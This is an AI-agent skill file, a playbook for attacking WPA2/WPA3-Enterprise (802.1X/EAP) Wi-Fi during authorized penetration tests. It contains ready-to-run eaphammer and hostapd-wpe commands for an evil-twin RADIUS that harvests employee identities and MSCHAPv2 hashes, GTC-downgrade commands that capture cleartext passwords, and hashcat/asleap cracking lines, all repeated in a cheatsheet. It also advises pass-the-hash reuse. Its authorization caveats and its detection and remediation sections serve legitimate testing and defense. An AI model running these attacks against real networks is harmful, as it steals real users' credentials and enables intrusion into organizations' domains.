---
name: godmode-wpa-enterprise
description: "Attack WPA2/WPA3-Enterprise (802.1X/EAP) in authorized assessments: stand up an evil-twin RADIUS with hostapd-wpe or eaphammer to harvest EAP identities and MSCHAPv2 challenge/response (crack with hashcat -m 5500 / asleap), exploit missing or misconfigured server-certificate validation in PEAP and EAP-TTLS, force EAP-method (GTC) downgrade to capture cleartext credentials, and relay/credential-capture flows. Covers EAP-TLS vs PEAP/TTLS/GTC, client cert-validation abuse, and WPA3-Enterprise 192-bit considerations. Load when a target shows WPA2/WPA3 Enterprise (AUTH MGT, 802.1X) and you need to capture or crack EAP credentials."
version: "1.0.0"
last_verified: "2026-12-25"
category: wireless
surface: "WPA2/WPA3-Enterprise (802.1X/EAP) Wi-Fi"
severity: critical
difficulty: advanced
triggers:
  - "wpa enterprise"
  - "802.1x attack"
  - "eap credentials"
  - "evil twin radius"
  - "eaphammer"
  - "hostapd-wpe"
  - "peap mschapv2 crack"
  - "gtc downgrade"
  - "eap-tls"
tags:
  - wireless
  - enterprise
  - 802-1x
  - eap
  - radius
  - evil-twin
  - credential-access
mitre:
  - T1557.004
  - T1557
  - T1110.002
  - T1040
  - T1649
capec:
  - CAPEC-94
  - CAPEC-611
  - CAPEC-49
cwe:
  - CWE-295
  - CWE-300
  - CWE-287
  - CWE-327
tools:
  - eaphammer
  - hostapd-wpe
  - hostapd-mana
  - asleap
  - hashcat
prerequisites:
  - godmode-rules-of-engagement
  - godmode-wifi-recon
related:
  - godmode-wifi
  - godmode-evil-twin
  - godmode-wpa3-sae
  - godmode-wpa2-psk
authorization: required
sources:
  - title: "eaphammer — Attacking WPA EAP and WPA2 EAP Networks (wiki)"
    url: "https://github.com/s0lst1c3/eaphammer/wiki/VIII.-Attacking-WPA-EAP-and-WPA2-EAP-Networks"
    kind: tool
  - title: "eaphammer — project / README"
    url: "https://github.com/s0lst1c3/eaphammer"
    kind: tool
  - title: "hostapd-wpe (OpenSecurityResearch)"
    url: "https://github.com/OpenSecurityResearch/hostapd-wpe"
    kind: tool
  - title: "asleap — MSCHAPv2 / LEAP cracking"
    url: "https://github.com/joswr1ght/asleap"
    kind: tool
  - title: "hashcat — mode 5500 NetNTLMv1 / MSCHAPv2"
    url: "https://hashcat.net/wiki/doku.php?id=example_hashes"
    kind: docs
  - title: "SpecterOps — Modern Wireless Tradecraft Pt I (EAP relay / evil twin)"
    url: "https://specterops.io/blog/2019/08/21/modern-wireless-attacks-pt-i-basic-rogue-ap-theory/"
    date: "2019-08"
    kind: research
  - title: "HackTricks — Pentesting Wifi (WPA-Enterprise)"
    url: "https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi"
    kind: research
---

# WPA2/WPA3-Enterprise (802.1X/EAP) — Evil-Twin RADIUS & EAP Credential Capture

Enterprise Wi-Fi authenticates each user against a RADIUS server over an EAP method, so there is no shared PSK to crack. The attack surface is the **client's willingness to talk to a rogue authentication server**: if a client doesn't rigorously validate the RADIUS server's certificate, an evil-twin AP + rogue RADIUS can complete (or downgrade) the EAP exchange and **harvest the user's credentials** (identity + MSCHAPv2 challenge/response, or cleartext via GTC). A single captured domain credential often unlocks far more than the Wi-Fi.

> **Authorization & RF:** This impersonates the corporate SSID and captures **real employee credentials** — extremely sensitive. Requires explicit written authorization, strict handling/destruction of captured creds, and a tight test window. The rogue AP transmits and may deauth clients to migrate them (affects bystanders). See `godmode-rules-of-engagement` and `godmode-wifi`.

## Quick Workflow

1. **Recon** (`godmode-wifi-recon`): confirm `AUTH MGT` / 802.1X, note SSID, channel, and the **EAP method(s)** clients use (PEAP, EAP-TTLS, EAP-TLS, EAP-GTC).
2. **If EAP-TLS (mutual certs):** no password to steal — pivot to cert/device theft or other vectors; evil-twin yields little.
3. **If PEAP / EAP-TTLS (password-based):** stand up an **evil-twin RADIUS** (eaphammer/hostapd-wpe) cloning the SSID; rely on weak/absent **server-cert validation** on clients.
4. **Capture** EAP identity + MSCHAPv2 challenge/response; or **force GTC downgrade** for cleartext.
5. **Crack** MSCHAPv2 offline (`hashcat -m 5500` / `asleap`) — or use the DES/NT-hash weakness for a near-guaranteed break.
6. **Prove impact** (valid domain creds) and **report** with remediation (cert pinning, EAP-TLS).

---

## Recon — identify the EAP method (decisive)

The EAP method determines whether evil-twin works:

| EAP method | Password-based? | Evil-twin outcome |
|---|---|---|
| **EAP-TLS** | No (mutual X.509) | Client authenticates the *server* cert AND presents its own — rogue RADIUS can't impersonate; little to steal. Pivot elsewhere. |
| **PEAP (MSCHAPv2)** | Yes | If client doesn't validate server cert → capture MSCHAPv2 challenge/response → crack. **Most common & most attackable.** |
| **EAP-TTLS (PAP/MSCHAPv2)** | Yes | Same; PAP inner = **cleartext** creds if captured. |
| **EAP-GTC** | Yes (cleartext token) | Cleartext creds; the target of GTC-downgrade. |

```bash
# from godmode-wifi-recon: AUTH MGT indicates Enterprise. Inspect EAP in a capture:
tshark -r cap.pcapng -Y "eap" -T fields -e eap.type -e eap.identity
# watch the AP->client EAP negotiation to see which methods are offered/accepted
```

---

## Attack — Evil-Twin RADIUS with eaphammer (primary)

**eaphammer** (s0lst1c3) wraps a modified **hostapd-wpe** to run targeted evil-twin attacks against WPA-Enterprise. It clones the SSID, presents a (self-signed or look-alike) server cert, and logs EAP identities + MSCHAPv2 hashes from clients that connect.

```bash
# 1. generate a server certificate (look-alike CN/org improves success on lax clients)
./eaphammer --cert-wizard

# 2. stand up the evil twin on the target SSID/channel and capture creds
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds
#   --creds       : harvest EAP identities + MSCHAPv2 challenge/response
#   output: identity + the hashcat-ready MSCHAPv2 line for each victim that associates
```

**hostapd-wpe** directly (the engine eaphammer builds on):

```bash
# edit hostapd-wpe.conf: interface, ssid, channel, eap_user file; then:
sudo hostapd-wpe hostapd-wpe.conf
# logs: username, challenge, response, and an asleap/john/hashcat-ready line
```

Clients only connect to the rogue RADIUS if they **don't validate the server certificate** (or validate it loosely). Misconfigured BYOD/manual profiles are the usual win; well-managed devices with pinned CA + server name will refuse.

---

## Attack — EAP Method (GTC) Downgrade

EAP method negotiation is driven by the AP, so a rogue AP can try to steer clients to the **weakest** method they'll accept. eaphammer's default behaviour attempts a **GTC downgrade first** (to capture cleartext), then falls back to stronger methods; a full weakest-first negotiation is available too.

```bash
# attempt GTC downgrade explicitly (cleartext creds if the client accepts)
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds --negotiate gtc-downgrade
# negotiate from weakest -> strongest (try everything)
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds --negotiate weakest
```

If a client accepts GTC, you get the password in cleartext (no cracking). Many mobile clients are especially exposed to this because they'll renegotiate methods readily. The structural fix requires changes to hostapd that upstream has not planned, so this remains viable against permissive clients.

---

## Cracking Captured MSCHAPv2

PEAP/EAP-TTLS with MSCHAPv2 yields a challenge/response you crack offline. MSCHAPv2's NT-hash-in-three-DES design is weak:

```bash
# hashcat: NetNTLMv1 / MSCHAPv2 == mode 5500
hashcat -m 5500 mschap.hash rockyou.txt -r rules/best64.rule

# asleap: dictionary attack against MSCHAPv2/LEAP challenge-response
asleap -C <challenge> -R <response> -W wordlist.txt

# structural weakness: MSCHAPv2 reduces to recovering the NT hash via DES;
# the third DES key has ~2^21 keyspace -> services like crack.sh can recover the NT hash
# near-deterministically, after which the response is trivially matched.
```

Recovering the password (or even just the **NT hash**) is often enough: the NT hash can be reused for domain auth (pass-the-hash) and the cleartext for anything password-based. Treat captured enterprise creds as a critical finding.

---

## EAP-TLS and WPA3-Enterprise notes

- **EAP-TLS** uses mutual certificates — there's no password to phish, and the client checks the server cert, so evil-twin RADIUS fails. Attack the **client private key/cert** (endpoint theft, exportable keys, weak enrollment) instead, or pivot to other access.
- **WPA3-Enterprise (192-bit / CNSA)** mandates stronger crypto and **server-cert validation**, and PMF is required — raising the bar. Standard WPA2-Enterprise in transition is still the soft target.

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes |
|---|---|---|---|
| ongoing | **GTC downgrade** to cleartext creds | PEAP/TTLS clients that accept GTC | eaphammer `--negotiate gtc-downgrade`; upstream hostapd fix not planned |
| ongoing | **Evil-twin RADIUS cred harvest** (eaphammer/hostapd-wpe) | clients not validating server cert | the dominant enterprise attack; relies on client misconfig |
| ongoing | **MSCHAPv2 → NT hash** recovery (DES weakness) | any PEAP/TTLS-MSCHAPv2 capture | hashcat -m 5500 / asleap / crack.sh; NT hash reuse (PtH) |
| 2024-05 | **SSID Confusion (CVE-2023-52424)** also lists 802.1X/EAP | enterprise clients | SSID not bound to key derivation — lure/downgrade aid |
| ongoing | **WPA3-Enterprise + mandatory cert validation** closes evil-twin | WPA3-Ent / 6 GHz | expect evil-twin to fail where properly deployed |

Verify any CVE/version claim against vendor/NVD advisories before reporting.

## Proving Impact (Safe PoC)

- The PoC is **valid, authorized-scope credentials** (or the NT hash) captured from a consenting test client, demonstrated against an in-scope auth check — **do not** use real employee creds beyond proving capture, and destroy captured data per the ROE.
- Screenshot the eaphammer/hostapd-wpe cred log (redact real usernames in the report as agreed) with timestamps.
- Prefer testing with a **designated test account/device** where the client's (mis)validation can be shown without exposing bystanders' passwords.

## Detection / Defender View

- **Rogue/evil-twin AP** advertising the corporate SSID on an unexpected BSSID/OUI/channel — core WIDS/WIPS (Cisco, Aruba/Mist, Ekahau) detection.
- **RADIUS logs:** EAP attempts to an **unknown NAS/AP**, spikes in MSCHAPv2 failures, identities seen authenticating off-network, or sudden GTC/weak-method requests (clients normally negotiate PEAP) → downgrade indicator.
- **EAP Nak storms:** eaphammer's method negotiation produces EAP-Nak frames a WIDS can flag.
- **Deauth** used to migrate clients to the twin shows the usual deauth signature (louder where PMF absent).
- **Client-side:** a cert-validation prompt / "can't verify server" on managed devices is the user-visible tell — train users to report it and (better) remove the choice via managed profiles.

## Remediation

- **Prefer EAP-TLS** (mutual certificates) — removes the password and the phishable server-trust decision.
- **If using PEAP/EAP-TTLS, enforce strict server-certificate validation on every client via managed profiles**: pin the **CA** *and* the **RADIUS server name/subject**, and **disable the user's ability to accept unknown certs**. This single control defeats evil-twin RADIUS.
- **Disable weak inner methods** (no EAP-GTC, no PAP) to stop downgrade-to-cleartext; use MSCHAPv2 only behind validated TLS, or move to EAP-TLS.
- **Use a dedicated, private CA** for RADIUS (not a public CA the attacker can mimic).
- **WPA3-Enterprise + PMF required**; enforce PMF on WPA2-Enterprise where supported.
- **Deploy WIPS** with rogue-AP containment and alert on unknown-NAS EAP attempts; segment Wi-Fi from sensitive assets.

## Engagement Cheatsheet

```bash
# 1. confirm Enterprise + EAP method -> godmode-wifi-recon
tshark -r cap.pcapng -Y "eap" -T fields -e eap.type -e eap.identity
# 2. evil-twin RADIUS (PEAP/TTLS targets)
./eaphammer --cert-wizard
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds
# 3. force cleartext via GTC downgrade
./eaphammer -i wlan0 --channel <CH> --auth wpa-eap --essid "CorpWiFi" --creds --negotiate gtc-downgrade
# 4. crack captured MSCHAPv2
hashcat -m 5500 mschap.hash rockyou.txt -r rules/best64.rule
asleap -C <challenge> -R <response> -W wordlist.txt
# 5. EAP-TLS target -> no password; pivot (cert/endpoint). Report cert-validation posture.
```

## Pitfalls & OPSEC

- **EAP-TLS kills this attack** — identify the method first; don't waste time standing up a twin against mutual-cert networks.
- **Well-managed clients refuse** the rogue cert (pinned CA + server name). A "secure" result here is a strong finding — report the correct config as evidence it works.
- **You are capturing real credentials** — handle, store, and destroy them per ROE; redact in reports; never reuse beyond proof-of-impact.
- **Deauth-to-migrate is noisy and affects bystanders** — minimize, respect PMF, and only if permitted.
- **Look-alike certs** (matching CN/org) raise success on lax clients but increase detectability and legal sensitivity — stay in scope.
- Captured MSCHAPv2 → NT hash enables **pass-the-hash** into AD; coordinate with `godmode-active-directory` workflows and keep it in authorized scope.

## Key References

- ATT&CK: T1557.004 (Evil Twin), T1557 (AiTM), T1110.002 (Password Cracking), T1040 (Network Sniffing), T1649 (Steal/Forge Auth Certs); CWE-295 (Improper Cert Validation), CWE-300, CWE-287, CWE-327; CAPEC-94/611/49.
- eaphammer — Attacking WPA EAP networks — https://github.com/s0lst1c3/eaphammer/wiki/VIII.-Attacking-WPA-EAP-and-WPA2-EAP-Networks
- eaphammer project — https://github.com/s0lst1c3/eaphammer
- hostapd-wpe — https://github.com/OpenSecurityResearch/hostapd-wpe
- asleap — https://github.com/joswr1ght/asleap
- hashcat example hashes (mode 5500) — https://hashcat.net/wiki/doku.php?id=example_hashes
- SpecterOps — Modern Wireless Attacks Pt I — https://specterops.io/blog/2019/08/21/modern-wireless-attacks-pt-i-basic-rogue-ap-theory/
- HackTricks — Pentesting Wifi — https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi
